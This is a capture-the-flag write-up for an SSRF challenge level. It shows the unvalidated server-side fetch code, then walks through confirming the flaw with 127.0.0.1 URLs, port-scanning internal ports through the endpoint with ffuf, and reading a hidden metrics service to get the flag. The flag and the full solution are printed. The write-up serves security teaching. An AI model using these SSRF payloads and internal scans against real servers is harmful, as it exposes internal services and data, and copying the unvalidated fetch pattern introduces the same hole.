# Level 4 — SSRF

## Vulnerability

`POST /api/writeups/import` accepts a `source_url` parameter and fetches it
server-side without any URL validation:

```js
const response = await fetch(source_url, { signal: AbortSignal.timeout(5000) });
const text = await response.text();
return res.json({ url: source_url, status: response.status, preview: text.substring(0, 1000) });
```

The response body is returned directly to the client as a "preview". Because the
request originates from inside the container, it can reach services bound to
`127.0.0.1` that are not exposed externally.

## Internal service

An internal metrics service (`internal/server.js`) runs on `127.0.0.1:8888` inside
the same container. Port 8888 is never mapped in `docker-compose.yml`, so it is
unreachable from outside. Its `/metrics` endpoint returns Flag 4.

## Exploit

### Step 1 — Confirm SSRF

Intercept the import request in Burp and change `source_url` to point at the server
itself:

```
source_url=http://127.0.0.1/
```

The response preview contains the Hub's own HTML — confirming the server fetches
whatever URL we supply.

### Step 2 — Port scan

Generate a port list and scan with ffuf:

```bash
seq 1 10000 > ports.txt

ffuf -w ./ports.txt \
     -u http://<CHALLENGE_IP>/api/writeups/import \
     -X POST \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -H "Cookie: session=<your_session_cookie>" \
     -d "source_url=http://127.0.0.1:FUZZ/" \
     -fr "Failed to fetch"
```

Or use Burp Intruder (Sniper, payload = ports.txt) on the `FUZZ` position.

Port 8888 returns a response with a noticeably different length from closed ports
(which return a "Failed to fetch" error).

### Step 3 — Probe the open port

```
source_url=http://127.0.0.1:8888/
```

The preview returns:

```json
{"service":"n0h4ts-metrics","status":"operational","version":"1.0.0"}
```

An internal metrics service — try the standard `/metrics` endpoint.

### Step 4 — Fetch the flag

```
source_url=http://127.0.0.1:8888/metrics
```

The preview contains:

```json
{"service":"n0h4ts-metrics","secret":"n0h4ts{ssrf_wr1t3up_1mp0rt_1nt3rn4l_l34k}"}
```

## Flag

```
n0h4ts{ssrf_wr1t3up_1mp0rt_1nt3rn4l_l34k}
```
